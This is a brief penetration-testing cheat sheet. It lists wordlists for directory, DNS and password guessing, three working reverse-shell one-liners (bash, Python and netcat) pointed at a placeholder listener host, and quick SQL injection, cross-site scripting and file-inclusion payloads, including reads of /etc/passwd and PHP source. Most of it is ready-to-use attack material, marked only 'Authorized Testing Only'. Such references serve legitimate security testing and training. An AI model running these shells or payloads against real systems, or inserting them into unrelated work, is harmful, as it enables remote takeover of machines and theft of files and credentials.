# Payloads & Wordlists Reference

## Essential Wordlists
- **SecLists** (`/usr/share/seclists/`): https://github.com/danielmiessler/SecLists
  - Discovery/Web-Content: `common.txt`, `raft-medium-directories.txt`
  - Discovery/DNS: `subdomains-top1million-5000.txt`
  - Passwords: `rockyou.txt` (`/usr/share/wordlists/rockyou.txt`)

## Reverse Shell One-Liners (Authorized Testing Only)
```bash
# Bash
bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1

# Python 3
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<LHOST>",<LPORT>));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Netcat (OpenBSD / -e)
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <LHOST> <LPORT> >/tmp/f
```

## Quick Web Payloads
- **SQLi**: `' OR 1=1--`, `' UNION SELECT NULL,NULL--`
- **XSS**: `<script>alert(1)</script>`, `<img src=x onerror=alert(1)>`
- **LFI**: `../../../../etc/passwd`, `php://filter/convert.base64-encode/resource=index.php`
